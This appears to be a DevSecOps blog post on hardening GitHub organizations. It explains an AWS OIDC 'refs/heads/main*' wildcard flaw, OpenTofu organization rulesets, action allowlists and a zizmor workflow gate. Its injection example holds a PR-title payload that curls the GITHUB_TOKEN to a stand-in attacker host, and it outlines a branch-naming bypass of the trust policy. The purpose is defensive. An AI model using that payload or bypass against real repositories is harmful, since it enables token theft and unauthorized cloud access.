---
layout: post
title: "GitHub Organization Rulesets as Code: Fixing the refs/heads/main* OIDC Bug, Pruning Action Wildcards, and Gating Workflows with zizmor"
seo_title: "GitHub Org Rulesets as Code: OIDC Bug Fix and zizmor Gate"
date: 2026-11-30 13:00:00 -0800
mermaid: true
description: "Why StringLike with 'repo:org/repo:ref:refs/heads/main*' lets any contributor create a branch named 'main-exploit' and bypass branch protection to assume your production AWS OIDC role—and how to lock down multi-org GitHub estates in OpenTofu with github_organization_ruleset, explicit owner/action@* allowlists, and automated zizmor workflow security gates."
image: /assets/images/diagrams/go-agents/github-org-rulesets-zizmor-workflow-gate.svg
tags: [github-actions, opentofu, terraform, security, oidc, devsecops, ci-cd, platform-engineering]
permalink: /blog/github-organization-rulesets-opentofu-zizmor-workflow-gate/
faqs:
  - question: "Why is 'repo:org/repo:ref:refs/heads/main*' a critical vulnerability in an AWS IAM GitHub OIDC trust policy?"
    answer: "When an IAM trust policy uses StringLike with a trailing asterisk directly after the branch name ('repo:org/repo:ref:refs/heads/main*'), the wildcard matches any branch whose name begins with 'main' — such as 'refs/heads/main-test' or 'refs/heads/main-exploit'. Because branch protection rules on 'main' do not apply to 'main-exploit', any developer with push access to the repository can push a branch named 'main-exploit' and assume the production AWS IAM role without a pull request review. Always use StringEquals for exact branch matches, or ensure a colon immediately follows 'main' ('repo:org/repo:ref:refs/heads/main:job_workflow_ref:...')."
  - question: "Why should you use github_organization_ruleset instead of per-repository github_branch_protection in OpenTofu?"
    answer: "Per-repository github_branch_protection resources require managing N separate state resources for N repositories and frequently miss newly created repositories until the next IaC sync. A single github_organization_ruleset targeting '~DEFAULT_BRANCH' enforces branch protection (no force-push, no deletion, required PR reviews, require_last_push_approval, CODEOWNERS, and required status workflows) across every current and future repository in the GitHub organization automatically."
  - question: "What does require_last_push_approval = true prevent in a GitHub ruleset?"
    answer: "Without require_last_push_approval = true ( combined with dismiss_stale_reviews_on_push = true), Contributor A can open a harmless pull request, get an approval from Contributor B, or approve Contributor B's PR after pushing a malicious final commit themselves, and immediately merge that unreviewed final commit to main. Enabling require_last_push_approval guarantees that the person who pushed the final commit can never be the sole approver of that commit."
  - question: "Why are 'owner/*' wildcards dangerous in GitHub Actions allowed_actions settings?"
    answer: "Allowlisting 'third-party-owner/*' in github_actions_organization_permissions trusts every past, present, and future repository in that owner's GitHub account or organization — including abandoned side projects, experimental forks, or unmaintained repos. Always pin explicit 'owner/action@*' patterns (or 'owner/monorepo/*@*' for multi-action monorepos) audited against active repositories."
  - question: "What is zizmor and what does it catch in GitHub Actions workflows?"
    answer: "zizmor is a fast, static security analysis tool for GitHub Actions YAML files. Running zizmor in CI on every pull request catches template/expression injection (untrusted github.event.issue.title expressions inside a shell run: block), dangerous pull_request_target checkouts, overly broad GITHUB_TOKEN permissions, credential leakage via actions/checkout persist-credentials, and cache-poisoning patterns before the workflow is merged."
---

In [our guide to GitHub Actions OIDC and Terraform state security](/blog/github-actions-oidc-job-workflow-ref-terraform-state-blast-radius/), we showed why standard branch-pinned OIDC (`sub = repo:org/repo:ref:refs/heads/main`) should be upgraded with custom `job_workflow_ref` subject claims.

Even after teams adopt OIDC federation, four GitHub organization and workflow governance gaps frequently leave the CI/CD control plane exposed: a single-character wildcard bug in OIDC branch matching, repository-by-repository branch protection drift, overly broad third-party Action allowlists, and unvalidated {% raw %}`${{ ... }}`{% endraw %} expression interpolations in workflow YAML files.

Here is the anatomy of the **`refs/heads/main*` branch-prefix wildcard bug**, followed by a complete OpenTofu reference configuration for **organization-wide GitHub Rulesets**, explicit **`owner/action@*` Action allowlists**, and automated **[`zizmor`](https://woodruffw.github.io/zizmor/)** static workflow security gates.

**Key takeaways**

- **Never put a wildcard `*` directly after a branch name (`refs/heads/main*`).** In AWS IAM `StringLike`, `repo:acme/app:ref:refs/heads/main*` matches `refs/heads/main-exploit`—allowing any developer to push an unreviewed branch prefixed with `main-` and assume your production IAM role without merging a PR!
- **Enforce branch governance once per org with `github_organization_ruleset`.** Target `~DEFAULT_BRANCH` at the organization level with `require_last_push_approval = true`, `dismiss_stale_reviews_on_push = true`, `require_code_owner_review = true`, `allowed_merge_methods = ["squash"]`, and `do_not_enforce_on_create = true`.
- **Replace third-party `owner/*` Action wildcards with explicit `owner/action@*` patterns.** Audit your organization's active repositories (commits in the last 60 days), allowlist only the exact actions they use, and set org-wide `default_workflow_permissions = "read"`.
- **Gate `.github/workflows/**` PRs with `CODEOWNERS` + `zizmor`.** Catch `pull_request_target` pwn requests, {% raw %}`${{ ... }}`{% endraw %} shell template injections, and `persist-credentials` leaks in CI before they ever reach `main`.
{: .key-takeaways}

---

![Four-part GitHub Organization Security Architecture in OpenTofu: Fixing the refs/heads/main* OIDC Bug, Organization Rulesets, Explicit Action Allowlists, and zizmor CI Gates](/assets/images/diagrams/go-agents/github-org-rulesets-zizmor-workflow-gate.svg)

---

## 1. The `refs/heads/main*` OIDC Wildcard Bug: How a Single Asterisk Bypasses Branch Protection

Look closely at this AWS IAM OIDC trust policy condition, which appears in hundreds of real-world Terraform modules and StackOverflow answers:

```json
{
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com"
    },
    "StringLike": {
      "token.actions.githubusercontent.com:sub": "repo:acme-org/billing-service:ref:refs/heads/main*"
    }
  }
}
```

Why did the author write `main*` with `StringLike` instead of `main` with `StringEquals`? Usually because someone noticed that custom OIDC subject claims append extra colon-delimited fields after the branch name, or because they copied a template that used `StringLike`.

Now look at what `refs/heads/main*` actually matches:
- `repo:acme-org/billing-service:ref:refs/heads/main` (the protected default branch)
- `repo:acme-org/billing-service:ref:refs/heads/main-hotfix` (**an unprotected feature branch!**)
- `repo:acme-org/billing-service:ref:refs/heads/main-exploit` (**an unprotected attacker branch!**)

In GitHub, your branch protection ruleset protects `main`. It does **not** protect a newly pushed branch named `main-exploit`.

Because there is no colon separator (`:`) between `main` and `*`, any contributor or compromised token with `contents: write` permission on the repository can push a brand-new branch named `main-exploit` containing a modified workflow file, trigger it on push or `workflow_dispatch`, and **AWS STS will happily issue production credentials to the unreviewed branch!**

### The Fix: Exact `StringEquals` or Colon-Terminated `job_workflow_ref`

1. **Best (with org-level `job_workflow_ref` custom subject template enabled):** Use `StringEquals` (no wildcards at all!) with the exact workflow path:

```json
{
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
      "token.actions.githubusercontent.com:sub": "repo:acme-org/billing-service:ref:refs/heads/main:job_workflow_ref:acme-org/billing-service/.github/workflows/deploy.yml@refs/heads/main"
    }
  }
}
```

2. **If you ever must use `StringLike` with a suffix claim:** Always put an explicit **colon (`:`)** immediately after `main` (`repo:acme-org/billing-service:ref:refs/heads/main:*`) so the branch token is delimited and `main-exploit` can never match.

---

## 2. Codifying Multi-Org Branch Governance with `github_organization_ruleset`

Even the strictest OIDC `sub` claim relies on one foundational invariant: **no unreviewed code or workflow file can be pushed directly to `main`.**

If you manage branch protections repository-by-repository using legacy `github_branch_protection` resources, two things inevitably go wrong across an organization with dozens of repositories:
1. Newly created repositories sit unprotected until someone remembers to add them to Terraform.
2. Rulesets created manually in the GitHub UI drift from or conflict with Terraform-managed rulesets.

Instead, enforce branch protection once at the organization level using a single authoritative **`github_organization_ruleset`** resource:

```hcl
resource "github_organization_ruleset" "primary_default_branch" {
  name        = "default-branch-protection"
  target      = "branch"
  enforcement = "active"

  conditions {
    ref_name {
      include = ["~DEFAULT_BRANCH"]
      exclude = []
    }
    repository_name {
      include = ["~ALL"]
      exclude = var.archived_or_mirror_repos
    }
  }

  bypass_actors {
    actor_id    = 1 # OrganizationAdmin (break-glass only, logged in org audit log)
    actor_type  = "OrganizationAdmin"
    bypass_mode = "always"
  }

  rules {
    deletion         = true
    non_fast_forward = true

    pull_request {
      allowed_merge_methods            = ["squash"]
      required_approving_review_count  = 1
      dismiss_stale_reviews_on_push    = true
      require_code_owner_review        = true
      require_last_push_approval       = true
      required_review_thread_resolution = true
    }

    required_workflows {
      do_not_enforce_on_create = true
      required_workflow {
        repository_id = var.central_security_workflows_repo_id
        path          = ".github/workflows/validate-ticket-and-workflows.yml"
        ref           = "main"
      }
    }
  }
}
```

### Why Three Settings in That Block Matter Most

- **`require_last_push_approval = true` + `dismiss_stale_reviews_on_push = true`:** Closes the classic "hijacked PR" attack. If User A opens a PR and User B approves it, User A cannot push a second commit and merge it; and User B cannot push a commit to User A's PR and approve their own commit. The human who approves the PR must never be the human who pushed the last commit.
- **`require_code_owner_review = true` paired with `.github/CODEOWNERS`:** Pinning `.github/workflows/**`, `.github/actions/**`, and `**/iam*.tf` to the platform security team in `CODEOWNERS` ensures no workflow or IAM trust policy can be added or modified without a security engineer's approval.
- **`do_not_enforce_on_create = true` on `required_workflows`:** When a new repository is initialized with its first commit, allowing initial branch creation before enforcing the required workflow prevents a chicken-and-egg bootstrap failure while still locking every subsequent commit.

*(Migration tip: Before applying a new `github_organization_ruleset`, run `gh api /orgs/{org}/rulesets` to inspect existing ClickOps rulesets, `tofu import` the primary ruleset ID, align its 4 rule blocks in HCL, and delete any duplicate legacy ClickOps rulesets so engineers don't see double status checks on PRs.)*

---

## 3. Pruning Third-Party `owner/*` Action Wildcards and Default `GITHUB_TOKEN` Permissions

Look at your GitHub Organization Settings under **Actions → General**. Two defaults quietly expand the blast radius of every workflow run in the organization:

1. **`default_workflow_permissions = "write"`:** Unless a workflow file explicitly declares `permissions: contents: read`, every job receives a read/write `GITHUB_TOKEN` that can push commits, create releases, and mutate branches.
2. **Allowlisting `third-party-owner/*` in `allowed_actions_config`:** When an engineer needs `some-vendor/setup-cli@v2`, an admin often adds `some-vendor/*` to the organization's allowed actions list. That wildcard doesn't just trust `setup-cli`; it trusts **every repository in `some-vendor`'s GitHub org**, including unmaintained demo repos or repos with weaker access controls.

Both settings can be locked down declaratively in OpenTofu:

```hcl
resource "github_organization_settings" "org_security" {
  billing_email                          = var.security_ops_email
  default_repository_permission          = "read"
  members_can_create_public_repositories = false
}

resource "github_actions_organization_permissions" "actions_lockdown" {
  allowed_actions      = "selected"
  enabled_repositories = "all"

  allowed_actions_config {
    github_owned_allowed = true
    verified_allowed     = false # Do not blindly trust the entire GitHub Marketplace!
    patterns_allowed     = local.allowed_action_patterns
  }
}
```

To build `local.allowed_action_patterns` without breaking developers:
- Scan only **active repositories** (for example, repositories with commits in the last 60 days) so dormant third-party actions from archived projects are not carried forward.
- Replace every third-party `owner/*` wildcard with explicit **`owner/action@*`** entries (using sub-path globs like `owner/monorepo/*@*` only for true multi-action monorepos).
- Where a workflow pulls in a third-party action just to post a PR comment, replace it with a 3-line native `gh pr comment` step using the pre-installed GitHub CLI—eliminating an unnecessary supply-chain dependency.

---

## 4. Gating Every Workflow Change with `zizmor` Static Analysis

Even with `CODEOWNERS` and an explicit action allowlist, a human reviewer can miss a subtle GitHub Actions expression-injection vulnerability during a busy afternoon code review:

{% raw %}
```yaml
# VULNERABLE: untrusted PR title/body is expanded directly by GitHub before Bash parses the script!
- name: Log PR title
  run: |
    echo "Validating PR: ${{ github.event.pull_request.title }}"
```
{% endraw %}

If an external user opens a PR titled `feat: $(curl -s https://evil.example/exfil?t=$GITHUB_TOKEN)`, Bash executes the command substitution during the workflow run. (The safe pattern is passing {% raw %}`${{ github.event.pull_request.title }}`{% endraw %} through an `env:` variable and referencing `"$PR_TITLE"` inside `run:`).

Rather than relying on human eyes to catch every {% raw %}`${{ ... }}`{% endraw %} interpolation or `pull_request_target` checkout trap, we added a dedicated **Workflow Security Gate** (`.github/workflows/workflow-security-gate.yml`) powered by **[`zizmor`](https://woodruffw.github.io/zizmor/)**:

```yaml
name: Workflow Security Gate
on:
  pull_request:
    paths:
      - ".github/workflows/**"
      - ".github/actions/**"

permissions:
  contents: read
  security-events: write

jobs:
  zizmor:
    name: zizmor static workflow analysis
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false

      - name: Run zizmor against .github/workflows and .github/actions
        uses: woodruffw/zizmor-action@v1
        with:
          inputs: .github/workflows .github/actions
          min-severity: medium
```

In under 5 seconds on every PR touching `.github/workflows/**`, `zizmor` flags:
1. **`template-injection`:** Untrusted {% raw %}`${{ github.event.* }}`{% endraw %} contexts interpolated directly into `run:` or `script:` blocks.
2. **`dangerous-triggers`:** `pull_request_target` or `workflow_run` workflows that check out untrusted PR head commits with access to secrets or write tokens.
3. **`artipacked`:** `actions/checkout` steps missing `persist-credentials: false` when followed by artifact upload steps (which can leak `.git/config` credentials into downloadable build artifacts).
4. **`excessive-permissions`:** Workflows requesting broad top-level write permissions instead of job-scoped read-only tokens.

When you combine **colon-terminated `job_workflow_ref` OIDC subjects** (no `refs/heads/main*` wildcards!), **org-wide OpenTofu rulesets** (`require_last_push_approval = true`), **explicit `owner/action@*` allowlists**, and **`zizmor` in CI**, your GitHub Actions control plane gets the same defense-in-depth engineering as the cloud infrastructure it deploys.
